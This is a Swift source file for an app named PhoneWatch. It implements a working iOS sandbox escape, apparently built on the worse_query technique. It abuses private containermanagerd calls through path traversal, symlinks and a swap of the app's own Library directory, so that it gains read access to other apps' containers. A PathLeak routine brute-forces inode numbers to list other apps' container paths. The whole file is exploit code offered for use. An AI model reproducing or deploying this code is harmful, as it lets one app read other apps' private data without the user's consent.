//
//  SandboxBridge.swift
//  PhoneWatch
//
//  Sandbox bridge for iOS 26 and 27 (worse_query by forcequitOS and 0xjohnny,
//  github.com/forcequitOS/worse_query, and the earlier bad_query part-domain traversal).
//  It asks containermanagerd for a sandbox extension on another app's container and consumes
//  the extension so this process can read the target for as long as the handle is held.
//
//  No App Group entitlement is required. Without an App Group container the bridge tries, in
//  order: the legacy part-domain traversal through the MobileGestalt system group, the geod
//  traversal, symlinks staged inside PhoneWatch's own Library/Caches, and finally a short swap
//  of PhoneWatch's own Library directory. If the build happens to carry an App Group container,
//  the class-7 App Group symlink from worse_query is tried first.
//

import Foundation
import Darwin

enum SandboxBridgeError: Int32, Error {
    case unsupported = -1
    case symbolsUnavailable = -2
    case queryFailed = -3
    case symlinkFailed = -4
    case queryRejected = -5
    case extensionRefused = -6
    case targetMissing = -255

    var message: String {
        switch self {
        case .unsupported:
            return "The sandbox bridge works on iOS 26 and 27."
        case .symbolsUnavailable:
            return "The iOS container manager is not available on this version of iOS."
        case .queryFailed:
            return "Couldn't ask iOS for the container."
        case .symlinkFailed:
            return "Couldn't prepare a temporary symlink in PhoneWatch's container."
        case .queryRejected:
            return "iOS refused the container request."
        case .extensionRefused:
            return "iOS refused the sandbox extension."
        case .targetMissing:
            return "That app container doesn't exist."
        }
    }
}

enum SandboxBridge {
    /// Optional: if the build happens to be signed with this App Group, its container is used
    /// for the class-7 symlink. Nothing requires it.
    static let appGroupIdentifier = "group.com.phonewatch.monitor"

    /// worse_query covers iOS 26.0 - 26.7.2 and iOS 27.x.
    static var isOperatingSystemSupported: Bool {
        let major = ProcessInfo.processInfo.operatingSystemVersion.majorVersion
        return major == 26 || major == 27
    }

    private static let queue = DispatchQueue(label: "app.phonewatch.sandbox.bridge")
    private static let symbols = WorseQuerySymbols()
    private static var didRecover = false

    // 0x8100000000 is include-path + extension type 3; 0x8000000000 is the older flag set.
    private static let generalFlagChoices: [UInt64] = [0x8100000000, 0x0000008000000000]
    private static let mobileGestaltGroup = "systemgroup.com.apple.mobilegestaltcache"
    private static let geodContainer = "com.apple.geod"
    private static let class2ParentMarker = "phonewatch.class2-parent.swap"
    private static let class2ParentDisabledMarker = "phonewatch.class2-parent.disabled"
    private static let class2ParentBackupName = "Library.phonewatch-swap"

    private enum Strategy: Hashable, CaseIterable {
        case appGroup
        case traversal13
        case traversal12
        case class2Stage
        case class2Subpath
        case class2Parent
    }

    private static var activeStrategy: Strategy?
    private static var failedStrategies: Set<Strategy> = []

    private static var strategyOrder: [Strategy] {
        var order: [Strategy] = []
        if appGroupContainerURL() != nil { order.append(.appGroup) }
        order.append(contentsOf: [.traversal13, .traversal12, .class2Stage, .class2Subpath, .class2Parent])
        return order
    }

    static var isAvailable: Bool {
        isOperatingSystemSupported && symbols != nil
    }

    /// Restores any temporary symlink state when a previous run stopped in the middle of a swap.
    static func prepare() {
        queue.sync {
            guard !didRecover else { return }
            didRecover = true
            restoreCachesDirectory()
            recoverClass2ParentIfNeeded()
        }
    }

    @discardableResult
    static func withAccess<T>(to path: String, _ body: (URL) throws -> T) throws -> T {
        try queue.sync {
            let handle = try makeExtension(for: path)
            defer {
                if handle >= 0 { symbols?.releaseExtension(handle) }
            }
            return try body(URL(fileURLWithPath: path))
        }
    }

    // MARK: - Strategy selection

    private static func makeExtension(for target: String) throws -> Int64 {
        guard isOperatingSystemSupported else { throw SandboxBridgeError.symbolsUnavailable }
        guard let symbols else { throw SandboxBridgeError.symbolsUnavailable }

        var info = stat()
        guard lstat(target, &info) == 0 else { throw SandboxBridgeError.targetMissing }

        if let active = activeStrategy {
            do {
                return try run(active, target: target, symbols: symbols)
            } catch let error as SandboxBridgeError {
                // The active strategy failed for this target; try the others without
                // discarding them permanently in case the failure is target-specific.
                var lastFailure = error
                for strategy in strategyOrder where strategy != active && !failedStrategies.contains(strategy) {
                    do {
                        let handle = try run(strategy, target: target, symbols: symbols)
                        activeStrategy = strategy
                        return handle
                    } catch let fallbackError as SandboxBridgeError {
                        lastFailure = fallbackError
                    } catch {}
                }
                throw lastFailure
            } catch {
                throw SandboxBridgeError.queryRejected
            }
        }

        // No strategy has succeeded yet. Remember the ones that fail so scanning hundreds of
        // containers does not retry a rejected query for each one.
        var lastFailure: SandboxBridgeError = .queryRejected
        for strategy in strategyOrder where !failedStrategies.contains(strategy) {
            do {
                let handle = try run(strategy, target: target, symbols: symbols)
                activeStrategy = strategy
                return handle
            } catch let error as SandboxBridgeError {
                lastFailure = error
                failedStrategies.insert(strategy)
            } catch {
                lastFailure = .queryRejected
                failedStrategies.insert(strategy)
            }
        }
        throw lastFailure
    }

    private static func run(_ strategy: Strategy, target: String, symbols: WorseQuerySymbols) throws -> Int64 {
        switch strategy {
        case .appGroup:
            return try makeAppGroupExtension(for: target, symbols: symbols)
        case .traversal13:
            return try makeTraversalExtension(
                for: target, containerClass: 13, identifier: mobileGestaltGroup,
                identifiersAreGroups: true, symbols: symbols
            )
        case .traversal12:
            return try makeTraversalExtension(
                for: target, containerClass: 12, identifier: geodContainer,
                identifiersAreGroups: false, symbols: symbols
            )
        case .class2Stage:
            return try makeClass2StageExtension(for: target, symbols: symbols)
        case .class2Subpath:
            return try makeClass2SubpathExtension(for: target, symbols: symbols)
        case .class2Parent:
            return try makeClass2ParentExtension(for: target, symbols: symbols)
        }
    }

    // MARK: - Class 7: optional App Group container

    private static func appGroupContainerURL() -> URL? {
        FileManager.default.containerURL(forSecurityApplicationGroupIdentifier: appGroupIdentifier)
    }

    private static func makeAppGroupExtension(for target: String, symbols: WorseQuerySymbols) throws -> Int64 {
        guard let groupURL = appGroupContainerURL() else { throw SandboxBridgeError.queryRejected }

        let fm = FileManager.default
        let libraryURL = groupURL.appendingPathComponent("Library", isDirectory: true)
        let cachesURL = libraryURL.appendingPathComponent("Caches", isDirectory: true)
        try? fm.createDirectory(at: libraryURL, withIntermediateDirectories: true)
        try? fm.removeItem(at: cachesURL)
        do {
            try fm.createSymbolicLink(atPath: cachesURL.path, withDestinationPath: target)
        } catch {
            restoreCachesDirectory()
            throw SandboxBridgeError.symlinkFailed
        }
        defer { restoreCachesDirectory() }

        let isAppGroupTarget = target.hasPrefix("/private/var/mobile/Containers/Shared/AppGroup")
            || target.hasPrefix("/var/mobile/Containers/Shared/AppGroup")
        let altFlags = isAppGroupTarget && ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 26
        let primary: UInt64 = altFlags ? 0x0000000800000000 : 0x0000008000000000
        var flags = [primary]
        for flag in generalFlagChoices where !flags.contains(flag) { flags.append(flag) }

        return try queryExtension(
            symbols: symbols, containerClass: 7, identifier: appGroupIdentifier,
            identifiersAreGroups: true, part: 3, partDomain: nil,
            flags: flags, target: target
        )
    }

    private static func restoreCachesDirectory() {
        guard let groupURL = appGroupContainerURL() else { return }
        let fm = FileManager.default
        let libraryURL = groupURL.appendingPathComponent("Library", isDirectory: true)
        let cachesURL = libraryURL.appendingPathComponent("Caches", isDirectory: true)
        try? fm.createDirectory(at: libraryURL, withIntermediateDirectories: true)
        if (try? fm.destinationOfSymbolicLink(atPath: cachesURL.path)) != nil {
            try? fm.removeItem(at: cachesURL)
        }
        var isDir: ObjCBool = false
        if !fm.fileExists(atPath: cachesURL.path, isDirectory: &isDir) || !isDir.boolValue {
            try? fm.removeItem(at: cachesURL)
            try? fm.createDirectory(at: cachesURL, withIntermediateDirectories: true)
        }
    }

    // MARK: - Class 13 / 12: part-domain traversal

    private static func makeTraversalExtension(
        for target: String,
        containerClass: UInt64,
        identifier: String,
        identifiersAreGroups: Bool,
        symbols: WorseQuerySymbols
    ) throws -> Int64 {
        guard symbols.querySetPartDomain != nil else { throw SandboxBridgeError.symbolsUnavailable }
        // From Library/Caches inside the reference container, go up past the root and back
        // down to the target. Validation of this field was added on iOS 27.2.
        let dots = Array(repeating: "..", count: 12).joined(separator: "/")
        let domain = dots + target
        return try queryExtension(
            symbols: symbols, containerClass: containerClass, identifier: identifier,
            identifiersAreGroups: identifiersAreGroups, part: 3, partDomain: domain,
            flags: generalFlagChoices, target: target
        )
    }

    // MARK: - Class 2: PhoneWatch's own container

    private struct AppContainer {
        let home: String
        let library: String
        let caches: String
        let bundleID: String
    }

    private static func appContainer() throws -> AppContainer {
        let home = NSHomeDirectory()
        guard !home.isEmpty, let bundleID = Bundle.main.bundleIdentifier, !bundleID.isEmpty else {
            throw SandboxBridgeError.queryFailed
        }
        let library = (home as NSString).appendingPathComponent("Library")
        let caches = (library as NSString).appendingPathComponent("Caches")
        let fm = FileManager.default
        try? fm.createDirectory(atPath: library, withIntermediateDirectories: true)
        try? fm.createDirectory(atPath: caches, withIntermediateDirectories: true)
        return AppContainer(home: home, library: library, caches: caches, bundleID: bundleID)
    }

    private static func makeClass2StageExtension(for target: String, symbols: WorseQuerySymbols) throws -> Int64 {
        guard symbols.querySetIdentifiers != nil, symbols.querySetPartDomain != nil else {
            throw SandboxBridgeError.symbolsUnavailable
        }
        let container = try appContainer()
        let fm = FileManager.default
        let tag = String(UUID().uuidString.prefix(8))
        let stage = (container.caches as NSString).appendingPathComponent(".pw_stage_\(tag)")
        let link = (container.caches as NSString).appendingPathComponent(".pw_link_\(tag)")
        let stageLibrary = (stage as NSString).appendingPathComponent("Library")
        let stageCaches = (stageLibrary as NSString).appendingPathComponent("Caches")

        try? fm.createDirectory(atPath: stageLibrary, withIntermediateDirectories: true)
        defer {
            try? fm.removeItem(atPath: link)
            try? fm.removeItem(atPath: stageCaches)
            try? fm.removeItem(atPath: stageLibrary)
            try? fm.removeItem(atPath: stage)
        }
        do {
            try fm.createSymbolicLink(atPath: stageCaches, withDestinationPath: target)
            try fm.createSymbolicLink(atPath: link, withDestinationPath: stage)
        } catch {
            throw SandboxBridgeError.symlinkFailed
        }

        let linkName = (link as NSString).lastPathComponent
        let domains = ["Library/Caches/\(linkName)", "Caches/\(linkName)", linkName]
        var lastFailure: SandboxBridgeError = .queryRejected
        for domain in domains {
            do {
                return try queryExtension(
                    symbols: symbols, containerClass: 2, identifier: container.bundleID,
                    identifiersAreGroups: false, part: 3, partDomain: domain,
                    flags: generalFlagChoices, target: target
                )
            } catch let error as SandboxBridgeError {
                lastFailure = error
            }
        }
        throw lastFailure
    }

    private static func makeClass2SubpathExtension(for target: String, symbols: WorseQuerySymbols) throws -> Int64 {
        guard symbols.querySetIdentifiers != nil, symbols.querySetPartDomain != nil else {
            throw SandboxBridgeError.symbolsUnavailable
        }
        let container = try appContainer()
        let fm = FileManager.default
        let tag = String(UUID().uuidString.prefix(8))
        let link = (container.caches as NSString).appendingPathComponent(".pw_link_\(tag)")
        do {
            try fm.createSymbolicLink(atPath: link, withDestinationPath: target)
        } catch {
            throw SandboxBridgeError.symlinkFailed
        }
        defer { try? fm.removeItem(atPath: link) }

        let leaf = (link as NSString).lastPathComponent
        let domains = [leaf, "Caches/\(leaf)", "Library/Caches/\(leaf)"]
        var lastFailure: SandboxBridgeError = .queryRejected
        for domain in domains {
            do {
                return try queryExtension(
                    symbols: symbols, containerClass: 2, identifier: container.bundleID,
                    identifiersAreGroups: false, part: 3, partDomain: domain,
                    flags: generalFlagChoices, target: target
                )
            } catch let error as SandboxBridgeError {
                lastFailure = error
            }
        }
        throw lastFailure
    }

    /// Temporarily moves PhoneWatch's own Library aside and puts a Caches symlink in its place,
    /// queries the app's own container, then restores Library. Requires rename() on Library to
    /// be allowed; iOS 27.2 refuses it, which fails cleanly before anything is moved. A marker
    /// in Documents lets the next launch recover and skip this strategy if a swap was interrupted.
    private static func makeClass2ParentExtension(for target: String, symbols: WorseQuerySymbols) throws -> Int64 {
        guard symbols.querySetIdentifiers != nil else { throw SandboxBridgeError.symbolsUnavailable }
        let fm = FileManager.default
        let container = try appContainer()
        guard let documents = documentsDirectory() else { throw SandboxBridgeError.queryFailed }
        let library = container.library
        let backup = (container.home as NSString).appendingPathComponent(class2ParentBackupName)
        let caches = container.caches
        let marker = documents.appendingPathComponent(class2ParentMarker)
        let disabled = documents.appendingPathComponent(class2ParentDisabledMarker)

        guard !fm.fileExists(atPath: disabled.path), !fm.fileExists(atPath: backup) else {
            throw SandboxBridgeError.queryRejected
        }
        try? Data("1".utf8).write(to: marker)
        do {
            try fm.moveItem(atPath: library, toPath: backup)
        } catch {
            try? fm.removeItem(at: marker)
            throw SandboxBridgeError.symlinkFailed
        }
        defer {
            let cachesIsSymlink = (try? fm.destinationOfSymbolicLink(atPath: caches)) != nil
            if cachesIsSymlink { try? fm.removeItem(atPath: caches) }
            try? fm.removeItem(atPath: library)
            if (try? fm.moveItem(atPath: backup, toPath: library)) != nil {
                try? fm.removeItem(at: marker)
            }
        }
        do {
            try fm.createDirectory(atPath: library, withIntermediateDirectories: true)
            try fm.createSymbolicLink(atPath: caches, withDestinationPath: target)
        } catch {
            throw SandboxBridgeError.symlinkFailed
        }
        return try queryExtension(
            symbols: symbols, containerClass: 2, identifier: container.bundleID,
            identifiersAreGroups: false, part: 3, partDomain: nil,
            flags: generalFlagChoices, target: target
        )
    }

    private static func documentsDirectory() -> URL? {
        let fm = FileManager.default
        guard let url = fm.urls(for: .documentDirectory, in: .userDomainMask).first else { return nil }
        try? fm.createDirectory(at: url, withIntermediateDirectories: true)
        return url
    }

    private static func recoverClass2ParentIfNeeded() {
        let fm = FileManager.default
        guard let documents = documentsDirectory() else { return }
        let home = NSHomeDirectory()
        let library = (home as NSString).appendingPathComponent("Library")
        let backup = (home as NSString).appendingPathComponent(class2ParentBackupName)
        let caches = (library as NSString).appendingPathComponent("Caches")
        let marker = documents.appendingPathComponent(class2ParentMarker)
        let disabled = documents.appendingPathComponent(class2ParentDisabledMarker)
        let markerExists = fm.fileExists(atPath: marker.path)
        let backupExists = fm.fileExists(atPath: backup)
        guard markerExists || backupExists else { return }

        var isDirectory: ObjCBool = false
        let libraryExists = fm.fileExists(atPath: library, isDirectory: &isDirectory) && isDirectory.boolValue
        let cachesIsSymlink = libraryExists && (try? fm.destinationOfSymbolicLink(atPath: caches)) != nil
        if backupExists && (!libraryExists || cachesIsSymlink) {
            if cachesIsSymlink { try? fm.removeItem(atPath: caches) }
            if libraryExists { try? fm.removeItem(atPath: library) }
            do {
                try fm.moveItem(atPath: backup, toPath: library)
                // A swap was interrupted mid-flight; do not risk another crash loop.
                try? Data("1".utf8).write(to: disabled)
            } catch {
                return
            }
        }
        try? fm.removeItem(at: marker)
    }

    // MARK: - Container manager query

    private static func queryExtension(
        symbols: WorseQuerySymbols,
        containerClass: UInt64,
        identifier: String,
        identifiersAreGroups: Bool,
        part: UInt64,
        partDomain: String?,
        flags: [UInt64],
        target: String
    ) throws -> Int64 {
        var lastFailure: SandboxBridgeError = .queryRejected
        for flag in flags {
            do {
                return try queryOnce(
                    symbols: symbols, containerClass: containerClass, identifier: identifier,
                    identifiersAreGroups: identifiersAreGroups, part: part,
                    partDomain: partDomain, flag: flag, target: target
                )
            } catch let error as SandboxBridgeError {
                lastFailure = error
            } catch {
                lastFailure = .queryRejected
            }
        }
        throw lastFailure
    }

    private static func queryOnce(
        symbols: WorseQuerySymbols,
        containerClass: UInt64,
        identifier: String,
        identifiersAreGroups: Bool,
        part: UInt64,
        partDomain: String?,
        flag: UInt64,
        target: String
    ) throws -> Int64 {
        guard let query = symbols.queryCreate() else { throw SandboxBridgeError.queryFailed }
        defer { symbols.queryFree(query) }

        symbols.querySetClass(query, containerClass)
        guard let xpc = symbols.xpcStringCreate(identifier) else { throw SandboxBridgeError.queryFailed }
        defer { symbols.xpcRelease(xpc) }
        if identifiersAreGroups {
            symbols.querySetGroupIdentifiers(query, xpc)
        } else {
            guard let setIdentifiers = symbols.querySetIdentifiers else {
                throw SandboxBridgeError.symbolsUnavailable
            }
            setIdentifiers(query, xpc)
        }
        symbols.querySetPart(query, part)
        if let partDomain, let setDomain = symbols.querySetPartDomain {
            setDomain(query, partDomain)
        }
        symbols.querySetFlags(query, flag)

        guard let result = symbols.queryGetSingleResult(query) else {
            throw SandboxBridgeError.queryRejected
        }
        guard let token = symbols.copySandboxToken(result) else {
            throw SandboxBridgeError.extensionRefused
        }
        defer { free(token) }

        let handle = symbols.consumeExtension(token)
        guard handle >= 0 else { throw SandboxBridgeError.extensionRefused }
        guard canOpen(target) else {
            symbols.releaseExtension(handle)
            throw SandboxBridgeError.extensionRefused
        }
        return handle
    }

    /// Checks that the consumed extension really opens the target before treating it as success.
    private static func canOpen(_ path: String) -> Bool {
        if let directory = opendir(path) {
            closedir(directory)
            return true
        }
        let fd = path.withCString { open($0, O_RDONLY | O_CLOEXEC | O_NONBLOCK) }
        if fd >= 0 {
            close(fd)
            return true
        }
        return false
    }
}

// MARK: - Private container manager symbols

private final class WorseQuerySymbols {
    typealias QueryCreateFn = @convention(c) () -> UnsafeMutableRawPointer?
    typealias QuerySetUInt64Fn = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    typealias QuerySetIdentifiersFn = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    typealias QuerySetCStringFn = @convention(c) (UnsafeMutableRawPointer?, UnsafePointer<CChar>?) -> Void
    typealias QueryGetSingleResultFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    typealias QueryFreeFn = @convention(c) (UnsafeMutableRawPointer?) -> Void
    typealias CopySandboxTokenFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
    typealias SandboxConsumeFn = @convention(c) (UnsafePointer<CChar>?) -> Int64
    typealias SandboxReleaseFn = @convention(c) (Int64) -> Int32
    typealias XPCStringCreateFn = @convention(c) (UnsafePointer<CChar>?) -> UnsafeMutableRawPointer?
    typealias XPCReleaseFn = @convention(c) (UnsafeMutableRawPointer?) -> Void

    let queryCreate: QueryCreateFn
    let querySetClass: QuerySetUInt64Fn
    let querySetGroupIdentifiers: QuerySetIdentifiersFn
    let querySetIdentifiers: QuerySetIdentifiersFn?
    let querySetFlags: QuerySetUInt64Fn
    let querySetPart: QuerySetUInt64Fn
    let querySetPartDomain: QuerySetCStringFn?
    let queryGetSingleResult: QueryGetSingleResultFn
    let queryFree: QueryFreeFn
    let copySandboxToken: CopySandboxTokenFn
    let consumeExtension: SandboxConsumeFn
    let releaseExtension: SandboxReleaseFn
    let xpcStringCreate: XPCStringCreateFn
    let xpcRelease: XPCReleaseFn

    init?() {
        guard let manager = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL) else { return nil }
        func fromManager(_ name: String) -> UnsafeMutableRawPointer? {
            dlsym(manager, name)
        }
        guard let pCreate = fromManager("container_query_create"),
              let pSetClass = fromManager("container_query_set_class"),
              let pSetGroups = fromManager("container_query_set_group_identifiers"),
              let pSetFlags = fromManager("container_query_operation_set_flags") ?? fromManager("container_query_set_flags"),
              let pSetPart = fromManager("container_query_operation_set_part") ?? fromManager("container_query_set_part"),
              let pGetResult = fromManager("container_query_get_single_result"),
              let pFree = fromManager("container_query_free"),
              let pCopyToken = fromManager("container_copy_sandbox_token") else { return nil }

        let pSetIDs = fromManager("container_query_set_identifiers")
        let pSetDomain = fromManager("container_query_operation_set_part_domain") ?? fromManager("container_query_set_part_domain")

        let xpcHandle = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW | RTLD_LOCAL)
        let mainHandle = dlopen(nil, RTLD_NOW)
        let defaultHandle = UnsafeMutableRawPointer(bitPattern: -2) // RTLD_DEFAULT
        func globalSymbol(_ name: String, preferring extra: UnsafeMutableRawPointer? = nil) -> UnsafeMutableRawPointer? {
            for handle in [extra, defaultHandle, mainHandle, xpcHandle] {
                if let handle, let symbol = dlsym(handle, name) { return symbol }
            }
            return nil
        }
        guard let pConsume = globalSymbol("sandbox_extension_consume"),
              let pRelease = globalSymbol("sandbox_extension_release"),
              let pXPCString = globalSymbol("xpc_string_create", preferring: xpcHandle),
              let pXPCRelease = globalSymbol("xpc_release", preferring: xpcHandle) else { return nil }

        queryCreate = unsafeBitCast(pCreate, to: QueryCreateFn.self)
        querySetClass = unsafeBitCast(pSetClass, to: QuerySetUInt64Fn.self)
        querySetGroupIdentifiers = unsafeBitCast(pSetGroups, to: QuerySetIdentifiersFn.self)
        querySetIdentifiers = pSetIDs.map { unsafeBitCast($0, to: QuerySetIdentifiersFn.self) }
        querySetFlags = unsafeBitCast(pSetFlags, to: QuerySetUInt64Fn.self)
        querySetPart = unsafeBitCast(pSetPart, to: QuerySetUInt64Fn.self)
        querySetPartDomain = pSetDomain.map { unsafeBitCast($0, to: QuerySetCStringFn.self) }
        queryGetSingleResult = unsafeBitCast(pGetResult, to: QueryGetSingleResultFn.self)
        queryFree = unsafeBitCast(pFree, to: QueryFreeFn.self)
        copySandboxToken = unsafeBitCast(pCopyToken, to: CopySandboxTokenFn.self)
        consumeExtension = unsafeBitCast(pConsume, to: SandboxConsumeFn.self)
        releaseExtension = unsafeBitCast(pRelease, to: SandboxReleaseFn.self)
        xpcStringCreate = unsafeBitCast(pXPCString, to: XPCStringCreateFn.self)
        xpcRelease = unsafeBitCast(pXPCRelease, to: XPCReleaseFn.self)
    }
}

// MARK: - Container enumeration (pathleak)

/// Finds child directories under a path by brute-forcing inode numbers with fsgetpath(), the same
/// path enumeration the worse_query proof of concept uses. Container names are UUIDs, so this is
/// far cheaper than guessing them.
enum PathLeak {
    private typealias FSGetPathFn = @convention(c) (UnsafeMutablePointer<CChar>?, Int, UnsafeMutableRawPointer?, UInt64) -> Int
    private typealias StatFSFn = @convention(c) (UnsafePointer<CChar>?, UnsafeMutableRawPointer?) -> Int32

    private static let defaultHandle = UnsafeMutableRawPointer(bitPattern: -2)
    private static let kernelHandle = dlopen("/usr/lib/system/libsystem_kernel.dylib", RTLD_NOW | RTLD_LOCAL)
    private static let mainHandle = dlopen(nil, RTLD_NOW)

    private static func resolve(_ name: String) -> UnsafeMutableRawPointer? {
        for handle in [defaultHandle, mainHandle, kernelHandle] {
            if let handle, let symbol = dlsym(handle, name) { return symbol }
        }
        return nil
    }

    static func childPaths(of directory: String) -> [String] {
        childPaths(of: [directory])[directory] ?? []
    }

    /// Finds direct children of several directories in a single inode pass.
    static func childPaths(of directories: [String]) -> [String: [String]] {
        guard let fsGetPathPtr = resolve("fsgetpath"), let statFSPtr = resolve("statfs") else { return [:] }
        let fsGetPath = unsafeBitCast(fsGetPathPtr, to: FSGetPathFn.self)
        let statFS = unsafeBitCast(statFSPtr, to: StatFSFn.self)

        var dirs: [String] = []
        for raw in directories {
            var dir = raw
            while dir.count > 1 && dir.hasSuffix("/") {
                dir.removeLast()
            }
            if !dir.isEmpty && !dirs.contains(dir) { dirs.append(dir) }
        }
        guard !dirs.isEmpty else { return [:] }

        // Containers all live on the data volume, the same one as this app's own sandbox.
        // statfs() on a parent may be denied by the sandbox, so prefer our own container.
        var info = statfs()
        var rc = NSHomeDirectory().withCString { path in
            withUnsafeMutablePointer(to: &info) { statFS(path, UnsafeMutableRawPointer($0)) }
        }
        if rc != 0, let first = dirs.first {
            rc = first.withCString { path in
                withUnsafeMutablePointer(to: &info) { statFS(path, UnsafeMutableRawPointer($0)) }
            }
        }
        guard rc == 0 else { return [:] }

        var prefixPairs: [(dir: String, prefix: String)] = []
        for dir in dirs {
            let variants: [String] = dir.hasPrefix("/private")
                ? [dir, String(dir.dropFirst("/private".count))]
                : [dir, "/private" + dir]
            for prefix in variants { prefixPairs.append((dir, prefix)) }
        }

        var maxInode = baselineInode()
        maxInode = min(max(maxInode, 200_000), 4_000_000)

        var fsid = info.f_fsid
        var buffer = [CChar](repeating: 0, count: Int(PATH_MAX))
        var results: [String: [String]] = [:]

        withUnsafeMutablePointer(to: &fsid) { fsidPtr in
            let rawFSID = UnsafeMutableRawPointer(fsidPtr)
            for inode in UInt64(1)...maxInode {
                let length = fsGetPath(&buffer, buffer.count, rawFSID, inode)
                guard length > 0 else { continue }
                let path = String(cString: buffer)
                for pair in prefixPairs where path.hasPrefix(pair.prefix + "/") {
                    let rest = path.dropFirst(pair.prefix.count + 1)
                    if rest.isEmpty || rest.contains("/") { continue }
                    let normalized = pair.dir + "/" + rest
                    if !(results[pair.dir]?.contains(normalized) ?? false) {
                        results[pair.dir, default: []].append(normalized)
                    }
                    break
                }
            }
        }
        return results
    }

    /// A freshly created file's inode is a good upper bound for the inodes in use on the volume.
    private static func baselineInode() -> UInt64 {
        let fm = FileManager.default
        let url = fm.temporaryDirectory.appendingPathComponent("phonewatch-inode-\(UUID().uuidString)")
        var inode: UInt64 = 0
        if (try? Data("phonewatch".utf8).write(to: url)) != nil {
            var info = stat()
            if lstat(url.path, &info) == 0 {
                inode = UInt64(info.st_ino)
            }
            try? fm.removeItem(at: url)
        }
        return inode
    }
}
